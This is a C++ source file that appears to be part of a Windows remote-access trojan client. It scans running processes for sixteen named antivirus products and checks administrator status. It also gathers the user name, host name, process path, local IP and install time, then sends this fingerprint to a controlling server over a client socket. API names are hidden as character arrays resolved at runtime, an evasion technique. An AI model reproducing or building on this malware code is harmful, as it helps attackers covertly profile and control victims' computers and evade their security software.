#pragma once
#include"pch.h"
#include <tlhelp32.h>

typedef BOOL(WINAPI *TD_AllocateAndInitializeSid)(PSID_IDENTIFIER_AUTHORITY pIdentifierAuthority, BYTE nSubAuthorityCount, DWORD nSubAuthority0, DWORD nSubAuthority1, DWORD nSubAuthority2, DWORD nSubAuthority3, DWORD nSubAuthority4, DWORD nSubAuthority5, DWORD nSubAuthority6, DWORD nSubAuthority7, PSID *pSid);
typedef BOOL(APIENTRY *TD_CheckTokenMembership)(HANDLE TokenHandle, PSID SidToCheck, PBOOL IsMember);
typedef PVOID(WINAPI *TD_FreeSid)(PSID pSid);
typedef BOOL (WINAPI *TD_GetUserNameA)(LPSTR lpBuffer,LPDWORD pcbBuffer);
typedef void (WINAPI* _GetSystemTimeAsFileTime)(LPFILETIME lpSystemTimeAsFileTime);
typedef BOOL (WINAPI* _FileTimeToLocalFileTime)(const FILETIME *lpFileTime, LPFILETIME     lpLocalFileTime);
typedef BOOL (WINAPI* _FileTimeToSystemTime)(const FILETIME *lpFileTime,LPSYSTEMTIME   lpSystemTime);

typedef struct
{
	char* Course;
	char* Name;
}AYSDFE;

AYSDFE g_AntiVirus_Data[] =
{
	{"360tray.exe",       "360卫士"},
	{"360sd.exe",         "360杀毒"},
	{"kxetray.exe",       "金山"},
	{"QQPCTray.exe",       "QQ管家"},
	{"HipsTray.exe",      "火绒"},
	{"avp.exe",           "卡巴"},
	{"egui.exe",          "ESET"},
	{"aswEngSrv.exe",      "Avast"},
	{"bdagent.exe",        "BitDefender"}, 
	{"nissrv.exe",		  "微软"}, 
	{"BaradAgent.exe",	"腾讯云盾"},
	{"AliYunDun.exe",	"阿里云盾"},
	{"MCPR.exe",	"McAfee"},
	{"avgnt.exe",	"小红伞"},
	{"NortonSecurity.exe",	"诺顿"},
	{"sepWscSvc64.exe",	"赛门铁克"}
	
};


void ssdd(string& av)
{

	HANDLE handle = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	PROCESSENTRY32* info = new PROCESSENTRY32;
	if (NULL == info)return;

	info->dwSize = sizeof(PROCESSENTRY32);

	if (Process32First(handle, info))
	{
		do
		{

			for(int i =0 ; i< sizeof(g_AntiVirus_Data)/sizeof(AYSDFE);i++)
			{
				if (_stricmp(info->szExeFile, g_AntiVirus_Data[i].Course) == 0)
				{
					av += g_AntiVirus_Data[i].Name;
				}
			}
		} while (Process32Next(handle, info));
	}
	CloseHandle(handle);
	delete info;
}


bool IsProcessRunAsAdmin()
{
	char szAdvapi32[] = { 'A','d','v','a','p','i','3','2','.','d','l','l','\0' };
	char szAllocateAndInitializeSid[] = { 'A','l','l','o','c','a','t','e','A','n','d','I','n','i','t','i','a','l','i','z','e','S','i','d','\0' };
	TD_AllocateAndInitializeSid  pAllocateAndInitializeSid = (TD_AllocateAndInitializeSid)GetProcAddress(LoadLibrary(szAdvapi32), szAllocateAndInitializeSid);
	char szCheckTokenMembership[] = { 'C','h','e','c','k','T','o','k','e','n','M','e','m','b','e','r','s','h','i','p','\0' };
	TD_CheckTokenMembership pCheckTokenMembership = (TD_CheckTokenMembership)GetProcAddress(LoadLibrary(szAdvapi32), szCheckTokenMembership);
	char szFreeSid[] = { 'F','r','e','e','S','i','d','\0' };
	TD_FreeSid pFreeSid = (TD_FreeSid)GetProcAddress(LoadLibrary(szAdvapi32), szFreeSid);
	SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;
	PSID AdministratorsGroup;

	BOOL  b = pAllocateAndInitializeSid(
		&NtAuthority,
		2,
		SECURITY_BUILTIN_DOMAIN_RID,
		DOMAIN_ALIAS_RID_ADMINS,
		0, 0, 0, 0, 0, 0,
		&AdministratorsGroup);

	if (b)
	{
		pCheckTokenMembership(NULL, AdministratorsGroup, &b);
		pFreeSid(AdministratorsGroup);
	}

	return  b == TRUE;
}

void GetTime(SYSTEMTIME* systemTime)
{
	char kernel32[] = {'K','e','r','n','e','l','3','2','.','d','l','l',0};
	char sGetSystemTime[] = {'G','e','t','S','y','s','t','e','m','T','i','m','e','A','s','F','i','l','e','T','i','m','e',0};
	char sFileTimeToLocal[] = {'F','i','l','e','T','i','m','e','T','o','L','o','c','a','l','F','i','l','e','T','i','m','e',0};
	char sFileTimeToSystem[] = {'F','i','l','e','T','i','m','e','T','o','S','y','s','t','e','m','T','i','m','e',0};

	HMODULE mod = LoadLibraryA(kernel32);

	_GetSystemTimeAsFileTime pGetSystemTimeAsFileTime =  (_GetSystemTimeAsFileTime)GetProcAddress(mod,sGetSystemTime);
	_FileTimeToLocalFileTime pFileTimeToLocalFileTime =  (_FileTimeToLocalFileTime)GetProcAddress(mod,sFileTimeToLocal);
	_FileTimeToSystemTime pFileTimeToSystemTime =  (_FileTimeToSystemTime)GetProcAddress(mod,sFileTimeToSystem);

	FILETIME fileTime;
	FILETIME localFileTime;

	pGetSystemTimeAsFileTime(&fileTime);

	if (pFileTimeToLocalFileTime(&fileTime,&localFileTime))
	{
		pFileTimeToSystemTime(&localFileTime,systemTime);
	}
}

void GetHostRemark(LPTSTR lpBuffer, UINT uSize)
{
	//获取主机名
	DWORD namelen = uSize;
	char* str = GetREGInfo("Remark");

	if (!strlen(str))GetComputerNameA(lpBuffer, &namelen);
	else strncpy(lpBuffer, str, uSize);
}

int SendLoginInfo(CClientSocket *pClient, DWORD dwSpeed)
{

	LOGININFO				LoginInfo = { 0 };

	LoginInfo.bToken = TOKEN_LOGIN;		


	lstrcat(LoginInfo.loadlip,pClient->m_szLocalIP);


	GetHostRemark(LoginInfo.HostName, sizeof(LoginInfo.HostName));


	LoginInfo.pid = GetCurrentProcessId();


	LoginInfo.dwSpeed = dwSpeed;


	LoginInfo.bUAC = IsProcessRunAsAdmin();
	
	string strData = "";

	ssdd(strData);
	strncpy_s(LoginInfo.szAntiVirus, strData.c_str(), sizeof(LoginInfo.szAntiVirus) - 1);


	char* pTime = GetREGInfo("Time");
	if ( lstrlen(pTime) == 0 )
	{ 
		time_t now ;
		struct tm *tm_now ;
		time(&now) ;
		tm_now = localtime(&now) ;
		wsprintf(pTime,"%d-%d-%d %d:%d",tm_now->tm_year+1900, tm_now->tm_mon+1, tm_now->tm_mday, tm_now->tm_hour, tm_now->tm_min) ;
	
		SetREGInfo("Time",pTime);

	}
	strncpy_s(LoginInfo.szInsTime, pTime, sizeof(LoginInfo.szInsTime) - 1);


	if (strlen(GetREGInfo("Group")))
	{
		strncpy_s(LoginInfo.szGroup, GetREGInfo("Group"), sizeof(LoginInfo.szGroup) - 1);
	}


	DWORD cdUsername = sizeof(LoginInfo.userName);
	char strUserName[] = { 'G', 'e', 't', 'U', 's', 'e', 'r', 'N', 'a', 'm', 'e', 'A', 0 };
	char szAdvapi32[] = { 'A','d','v','a','p','i','3','2','.','d','l','l','\0' };
	TD_GetUserNameA  pUserNameA = (TD_GetUserNameA)GetProcAddress(LoadLibrary(szAdvapi32), strUserName);
	pUserNameA(LoginInfo.userName, &cdUsername);


	GetTime(&LoginInfo.Time);


	GetModuleFileNameA(0,LoginInfo.ProName,MAX_PATH);

	int nRet = pClient->Send((LPBYTE)&LoginInfo, sizeof(LOGININFO));

	return nRet;
}
